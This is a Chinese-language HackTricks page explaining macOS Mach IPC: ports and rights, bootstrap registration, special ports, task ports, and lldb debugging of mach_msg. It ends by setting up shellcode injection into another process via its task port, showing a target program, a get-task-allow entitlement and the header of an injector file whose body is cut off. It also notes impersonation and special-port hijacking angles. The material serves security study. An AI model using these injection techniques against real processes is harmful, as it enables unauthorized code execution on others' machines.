# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - 进程间通信

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>通过端口进行 Mach 消息传递

### <span class="translation-source-anchor" id="basic-information"></span>基本信息

Mach 将**任务**作为共享资源的**最小单位**，每个任务可以包含**多个线程**。这些**任务和线程分别与 POSIX 进程和线程一一对应**。

任务之间通过 Mach 进程间通信（IPC）进行通信，使用单向通信通道。**消息在端口之间传递**，端口的作用类似于由内核管理的**消息队列**。

**端口**是 Mach IPC 的**基本**元素。它可用于**发送和接收**消息。

每个进程都有一个**IPC 表**，其中可以找到该进程的**Mach 端口**。Mach 端口的名称实际上是一个数字（指向内核对象的指针）。

进程还可以将端口名称及其权限**发送给另一个任务**，内核随后会在**另一个任务的 IPC 表**中创建相应条目。

### <span class="translation-source-anchor" id="port-rights"></span>端口权限

端口权限定义了任务可以执行哪些操作，是这种通信的关键。可用的**端口权限**包括（[定义见此处](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)）：<sup>[[1]](#references)</sup>

- **接收权限**，允许接收发送到该端口的消息。Mach 端口是 MPSC（多生产者、单消费者）队列，这意味着整个系统中每个端口**最多只能有一个接收权限**（不同于管道，多个进程都可以持有同一管道读端的文件描述符）。
  - 拥有**接收权限的任务**可以接收消息并**创建发送权限**，从而发送消息。最初，只有**所属任务对其端口拥有接收权限**。
  - 如果接收权限的所有者**退出**或将其终止，**发送权限就会失效（变为死名）**。
- **发送权限**，允许向该端口发送消息。
  - 发送权限可以**克隆**，因此拥有发送权限的任务可以克隆该权限，并**授予第三个任务**。
  - 请注意，**端口权限**也可以通过 Mach 消息**传递**。
- **一次性发送权限**，允许向该端口发送一条消息，之后便会消失。
  - 此权限**不能** **克隆**，但可以**转移**。
- **端口集权限**表示的是一个 _端口集_，而非单个端口。从端口集中取出消息时，实际取出的是其中某个端口的消息。端口集可用于同时监听多个端口，功能很像 Unix 中的 `select`/`poll`/`epoll`/`kqueue`。
- **死名**并非真正的端口权限，只是一个占位符。端口销毁后，所有现存的该端口权限都会变为死名。

**任务可以将 SEND 权限转交给其他任务**，使其能够向自己发送消息。**SEND 权限也可以克隆，因此任务可以复制该权限并授予第三个任务**。结合名为**引导服务器**的中间进程，即可实现任务之间的有效通信。

### <span class="translation-source-anchor" id="file-ports"></span>文件端口

文件端口允许将文件描述符封装在 Mach 端口中（使用 Mach 端口权限）。可以使用 `fileport` 和 `fileport_makeport` 从给定的文件描述符创建文件端口，也可以使用 `fileport` 和 `fileport_makefd` 从文件端口创建文件描述符。

### <span class="translation-source-anchor" id="establishing-a-communication"></span>建立通信

如前所述，可以通过 Mach 消息发送权限；但是，**若没有权限，就无法发送 Mach 消息**。那么，最初的通信是如何建立的？

这需要借助**引导服务器**（macOS 中的 **launchd**）。由于**所有人都可以获得指向引导服务器的 SEND 权限**，因此可以向它请求向另一个进程发送消息的权限：

1. 任务 **A** 创建一个**新端口**，并获得该端口的 **RECEIVE 权限**。
2. 任务 **A** 持有 RECEIVE 权限，因此会**为该端口生成 SEND 权限**。
3. 任务 **A** 与**引导服务器**建立**连接**，并**向其发送该端口的 SEND 权限**；这个端口是在最开始时创建的。
   - 请记住，任何人都可以获得指向引导服务器的 SEND 权限。
4. 任务 A 向引导服务器发送 `bootstrap_register` 消息，将给定端口**关联到一个名称**，例如 `com.apple.taska`。
5. 任务 **B** 与**引导服务器**交互，以通过引导**查询服务**名称（`bootstrap_lookup`）。为便于引导服务器响应，任务 B 会在查询消息中向其发送一个**指向先前创建的端口的 SEND 权限**。如果查询成功，**服务器会复制从任务 A 收到的 SEND 权限**，并将其**传送给任务 B**。
   - 请记住，任何人都可以获得指向引导服务器的 SEND 权限。
6. 有了这个 SEND 权限，**任务 B**就能够**向** **任务 A** **发送消息**。
7. 若要实现双向通信，通常任务 **B** 会创建一个新端口，并为其设置 **RECEIVE** 权限和 **SEND** 权限，然后将 **SEND 权限交给任务 A**，这样任务 A 就能向任务 B 发送消息（实现双向通信）。

引导服务器**无法验证**任务所声称的服务名称。这意味着某个**任务**可能会**冒充任意系统任务**，例如谎称自己是**授权服务**，然后批准所有请求。

随后，Apple 将**系统提供的服务名称**存储在安全配置文件中，这些文件位于受 **SIP** 保护的目录：`/System/Library/LaunchDaemons` 和 `/System/Library/LaunchAgents`。每个服务名称旁边还**存储着与之关联的二进制文件**。引导服务器会为这些服务名称分别创建并持有一个 **RECEIVE 权限**。

对于这些预定义服务，**查询流程略有不同**。查询某个服务名称时，launchd 会动态启动该服务。新的工作流程如下：

- 任务 **B** 发起对某个服务名称的引导**查询**。
- **launchd** 检查任务是否正在运行；如果没有运行，就**启动**它。
- 任务 **A**（服务）执行**引导签入**（`bootstrap_check_in()`）。此时，**引导服务器**会创建一个 SEND 权限并保留该权限，然后将 **RECEIVE 权限转交给任务 A**。
- launchd 会复制该 **SEND 权限并发送给任务 B**。
- 任务 **B** 会生成一个新端口，并赋予其 **RECEIVE** 权限和 **SEND** 权限，然后将 **SEND 权限授予任务 A**（即 svc），以便它能够向 TASK B 发送消息（双向通信）。

不过，此流程仅适用于预定义的系统任务。非系统任务仍按原先所述方式运行，因此可能会被冒名顶替。

> [!CAUTION]
> 因此，launchd 绝不能崩溃，否则整个系统都会崩溃。

### <span class="translation-source-anchor" id="a-mach-message"></span>Mach 消息

[在此处了解更多信息](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

`mach_msg` 函数本质上是一个系统调用，用于发送和接收 Mach 消息。该函数要求将待发送的消息作为第一个参数。消息必须以 `mach_msg_header_t` 结构体开头，后面接实际的消息内容。该结构体定义如下：

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

拥有 _**接收权限**_ 的进程可以在 Mach 端口上接收消息。相应地，**发送方**获得 _**发送**_ 权限或 _**一次性发送权限**_。一次性发送权限仅用于发送一条消息，发送后即失效。<sup>[[11]](#references)</sup>

第一个字段 **`msgh_bits`** 是一个位图：

- 第一位（最高有效位）用于指示消息是否为复杂消息（下文将详细说明）
- 第 3 位和第 4 位由内核使用
- 第二个字节的 **5 个最低有效位**可用于表示 **voucher**：一种用于发送键值组合的其他类型端口。
- 第三个字节的 **5 个最低有效位**可用于表示 **本地端口**
- 第四个字节的 **5 个最低有效位**可用于表示 **远程端口**

voucher、本地端口和远程端口中可指定的类型如下（参见 [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)）：<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

例如，可以使用 `MACH_MSG_TYPE_MAKE_SEND_ONCE` 来**指示**应为此端口派生并转移一个**一次性发送** **权限**。也可以指定 `MACH_PORT_NULL`，以阻止接收方回复。

为了实现便捷的**双向通信**，进程可以在 Mach **消息头**中指定一个 **Mach 端口**，称为 _回复端口_（**`msgh_local_port`**），消息的**接收方** 可以通过该端口对这条消息**发送回复**。

> [!TIP]
> 请注意，这种双向通信方式用于需要回复的 XPC 消息（`xpc_connection_send_message_with_reply` 和 `xpc_connection_send_message_with_reply_sync`）。不过，通常会如前所述**创建不同的端口**来实现双向通信。

消息头的其他字段包括：

- `msgh_size`：整个数据包的大小。
- `msgh_remote_port`：发送此消息所使用的端口。
- `msgh_voucher_port`：[Mach voucher](https://robert.sesek.com/2023/6/mach_vouchers.html)。
- `msgh_id`：此消息的 ID，由接收方解释。

> [!CAUTION]
> 请注意，**mach 消息通过 `mach port`发送**。这是内置于 mach 内核中的一种通信通道，具有**单个接收方**和**多个发送方**。**多个进程**可以向 mach 端口**发送消息**， 但在任何时刻，只有**单个进程可以读取**该端口中的消息。

消息由 **`mach_msg_header_t`** 头部、**正文**以及（如有）**尾部**组成，并且可以授予回复该消息的权限。在这些情况下，内核只需将消息从一个任务传递到另一个任务。

**尾部**是**内核添加到消息中的信息**（用户无法设置），可以在接收消息时通过标志 `MACH_RCV_TRAILER_<trailer_opt>` 请求（可请求不同的信息）。

#### <span class="translation-source-anchor" id="complex-messages"></span>复杂消息

不过，还有其他更**复杂**的消息，例如传递额外端口权限或共享内存的消息；在这些情况下，内核还需要将这些对象发送给接收方。此时，头部中最重要的位 `msgh_bits` 会被置位。

可传递的描述符定义于 [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)：<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

在 32 位系统中，所有描述符都是 12B，描述符类型位于第 11 个字节。在 64 位系统中，大小各不相同。

> [!CAUTION]
> 内核会将描述符从一个任务复制到另一个任务，但会先**在内核内存中创建副本**。这种被称为“风水”的技术已在多个漏洞利用中遭到滥用：通过让进程向自身发送描述符，**使内核将数据复制到自己的内存中**。随后，进程便可以接收这些消息（内核会释放它们）。
>
> 还可以**向存在漏洞的进程发送端口权限**，这些端口权限会直接出现在该进程中（即使它没有处理这些权限）。

### <span class="translation-source-anchor" id="mac-ports-apis"></span>Mac 端口 API

请注意，端口与任务命名空间相关联，因此创建或查找端口时，也会查询任务命名空间（更多信息见 `mach/mach_port.h`）：<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**：**创建**一个端口。
  - `mach_port_allocate` 也可以创建一个**端口集**：一组端口的接收权限。收到消息时，会指明消息来自哪个端口。
- `mach_port_allocate_name`：更改端口名称（默认为 32 位整数）
- `mach_port_names`：获取目标的端口名称
- `mach_port_type`：获取任务对某个名称拥有的权限
- `mach_port_rename`：重命名端口（类似于用于文件描述符的 dup2）
- `mach_port_allocate`：分配新的 RECEIVE、PORT_SET 或 DEAD_NAME
- `mach_port_insert_right`：在拥有 RECEIVE 权限的端口中创建新的权限
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**：用于**发送和接收 mach 消息**的函数。overwrite 版本允许为消息接收指定不同的缓冲区（另一个版本会直接重复使用同一缓冲区）。

### <span class="translation-source-anchor" id="debug-mach_msg"></span>调试 mach_msg

由于函数 **`mach_msg`** 和 **`mach_msg_overwrite`** 用于发送和接收消息，因此在它们上设置断点即可检查已发送和接收的消息。

例如，开始调试任意一个可调试的应用程序，因为它会加载 **`libSystem.B`，而该库会使用此函数**。

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

要获取 **`mach_msg`** 的参数，请检查寄存器。这些就是参数（来自 [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)）：

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

从寄存器中获取值：

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

检查第一个参数以查看消息头：

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

这种 `mach_msg_bits_t` 类型很常见，可用于允许回复。

### <span class="translation-source-anchor" id="enumerate-ports"></span>枚举端口

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**name** 是分配给端口的默认名称（注意它在前 3 个字节中如何**递增**）。**`ipc-object`** 是端口经过**混淆处理**的唯一**标识符**。\
另请注意，只有 **`send`** 权限的端口可以**标识其所有者**（端口名称 + PID）。\
还请注意，使用 **`+`** 表示**连接到同一端口的其他任务**。

也可以使用 [**procesxp**](https://www.newosxbook.com/tools/procexp.html) 查看**已注册的服务名称**（由于需要 `com.apple.system-task-port`，因此需禁用 SIP）：

```
procesp 1 ports
```

你可以从 [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz) 下载此工具并安装到 iOS 上

### <span class="translation-source-anchor" id="code-example"></span>代码示例

注意，**发送方** **分配**了一个端口，为名称 `org.darlinghq.example` 创建了一个**发送权限**，并将其发送给**bootstrap 服务器**；同时，发送方请求了该名称的**发送权限**并用它 来**发送消息**。<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>特权端口

某些特殊端口允许任务在拥有其 **SEND** 权限时**执行某些敏感操作或访问某些敏感数据**。从攻击者的角度来看，这些端口值得关注，因为它们既具备相关能力，也能**在任务之间共享 SEND 权限**。

### <span class="translation-source-anchor" id="host-special-ports"></span>主机特殊端口

这些端口以数字表示。

可以通过调用 **`host_get_special_port`** 获取 **SEND** 权限，通过调用 **`host_set_special_port`** 获取 **RECEIVE** 权限。不过，这两个调用都需要 **`host_priv`** 端口，而只有 root 才能访问该端口。此外，过去 root 可以调用 **`host_set_special_port`** 劫持任意端口，例如通过劫持 `HOST_KEXTD_PORT` 来绕过代码签名（现在 SIP 会阻止这种做法）。

这些端口分为 2 组：**前 7 个端口由内核拥有**，分别是 1 `HOST_PORT`、2 `HOST_PRIV_PORT`、3 `HOST_IO_MASTER_PORT` 和 7 `HOST_MAX_SPECIAL_KERNEL_PORT`。\
编号**从** **8**开始的端口由**系统守护进程拥有**，其声明可在 [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Host 端口**：如果进程对此端口具有 **SEND** 权限，就可以通过调用以下例程获取有关**系统**的**信息**：
  - `host_processor_info`：获取处理器信息
  - `host_info`：获取主机信息
  - `host_virtual_physical_table_info`：虚拟/物理页表（需要 MACH_VMDEBUG）
  - `host_statistics`：获取主机统计信息
  - `mach_memory_info`：获取内核内存布局
- **Host Priv 端口**：对该端口拥有 **SEND** 权限的进程可以执行**特权操作**，例如显示启动数据或尝试加载内核扩展。**进程必须是 root 用户**才能获得此权限。
  - 此外，要调用 **`kext_request`** API，还需要具备其他授权 **`com.apple.private.kext*`**，这些授权仅授予 Apple 二进制文件。
  - 还可以调用以下例程：
    - `host_get_boot_info`: Get `machine_boot_info()`
    - `host_priv_statistics`：获取特权统计信息
    - `vm_allocate_cpm`：分配连续物理内存
    - `host_processors`：获取主机处理器的发送权限
    - `mach_vm_wire`：使内存驻留
  - 由于 **root** 可以访问此权限，因此可以调用 `host_set_[special/exception]_port[s]` 来**劫持主机特殊端口或异常端口**。

可以通过运行以下命令**查看所有主机特殊端口**：

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>任务特殊端口

这些端口为众所周知的服务预留。可以通过调用 `task_[get/set]_special_port` 获取或设置它们。它们定义在 `task_special_ports.h` 中：

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

来自[此处](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)：<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[任务自身的发送权限]：用于控制此任务的端口。用于发送会影响该任务的消息。此端口由 **mach_task_self（参见下文“任务端口”）** 返回。
- **TASK_BOOTSTRAP_PORT**\[bootstrap 发送权限]：任务的 bootstrap 端口。用于发送消息，以请求返回其他系统服务端口。
- **TASK_HOST_NAME_PORT**\[主机自身的发送权限]：用于请求有关所在主机信息的端口。此端口由 **mach_host_self**返回。
- **TASK_WIRED_LEDGER_PORT**\[ledger 发送权限]：该端口标识此任务用于获取内核固定内存的来源。
- **TASK_PAGED_LEDGER_PORT**\[账本发送权限]：指定此任务从哪个源获取其默认内存管理内存的端口。

### <span class="translation-source-anchor" id="task-ports"></span>任务端口

最初，Mach 没有“进程”，而是有“任务”，其概念更像是线程的容器。Mach 与 BSD 合并后，**每个任务都与一个 BSD 进程关联**。因此，每个 BSD 进程都有作为进程所需的详细信息，而每个 Mach 任务也有其内部机制（不存在的 pid 0 除外，它是 `kernel_task`）。

有两个与此相关的函数非常值得关注：<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`：获取与指定 `pid` 对应任务端口的 SEND 权限，并将其交给指定的 `target_task_port`（通常是调用方任务，它使用了 `mach_task_self()`；但也可以是指向其他任务的 SEND 端口）。
- `pid_for_task(task, &pid)`：给定某个任务的 SEND 权限，查找该任务关联的 PID。

若要在任务内部执行操作，任务需要通过调用 `mach_task_self()` 获取自身的 `SEND` 权限（该调用会使用 `task_self_trap` (28)）。拥有此权限后，任务可以执行多种操作，例如：

- `task_threads`：获取该任务各线程任务端口的 SEND 权限
- `task_info`：获取任务信息
- `task_suspend/resume`：挂起或恢复任务
- `task_[get/set]_special_port`
- `thread_create`：创建线程
- `task_[get/set]_state`：控制任务状态
- 更多内容请参阅 [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> 请注意，拥有**其他任务**的任务端口的 SEND 权限后，就可以对该任务执行上述操作。

此外，任务端口也是 **`vm_map`** 端口，调用方可以通过 `vm_read()` 和 `vm_write()` 等函数**读取和操纵任务内存**。这意味着，拥有另一个任务任务端口 SEND 权限的任务可以**向该任务注入代码**。

请记住，**内核也是一个任务**，因此，如果有人设法获得对 **`kernel_task`** 的 **SEND 权限**，就能让内核执行任意操作（越狱）。

- 调用 `mach_task_self()` 可**获取**调用方任务的此端口名称。此端口仅会在 **`exec()`** 期间**继承**；通过 `fork()` 创建的新任务会获得新的任务端口（特殊情况下，在 suid 二进制文件中执行 `exec()` 后，任务也会获得新的任务端口）。生成任务并获取其端口的唯一方法，是在执行 `fork()` 时进行[“端口交换操作”](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html)。
- 访问该端口的限制如下（来自二进制文件 `AppleMobileFileIntegrity` 中的 `macos_task_policy`）：
  - 如果应用具有 **`com.apple.security.get-task-allow` 权限**，则**同一用户的进程可以访问该任务端口**（通常由 Xcode 添加以便调试）。**公证**流程不会允许在正式发布版本中使用此权限。
  - 具有 **`com.apple.system-task-ports`** 权限的应用可以获取**任意进程的任务端口**，内核除外。在较旧版本中，它称为 **`task_for_pid-allow`**。此权限仅授予 Apple 应用。
  - **Root 可以访问任务端口**，这些应用**未**使用**强化**运行时编译（且并非来自 Apple）。

**任务名称端口：** 一种权限较低的 _任务端口_。它引用任务，但不允许对其进行控制。通过它似乎唯一能调用的功能是 `task_info()`。

### <span class="translation-source-anchor" id="thread-ports"></span>线程端口

线程也有相关联的端口，可由调用 **`task_threads`** 的任务以及通过 `processor_set_threads` 获取的处理器查看。对线程端口拥有 SEND 权限后，就可以使用 `thread_act` 子系统中的函数，例如：

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

任何线程都可以通过调用 **`mach_thread_sef`** 获取此端口。

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>通过任务端口在线程中注入 Shellcode

你可以从以下位置获取 Shellcode：


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

**编译**前面的程序并添加**权限**，即可使用同一用户身份注入代码（否则需要使用 **sudo**）。<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


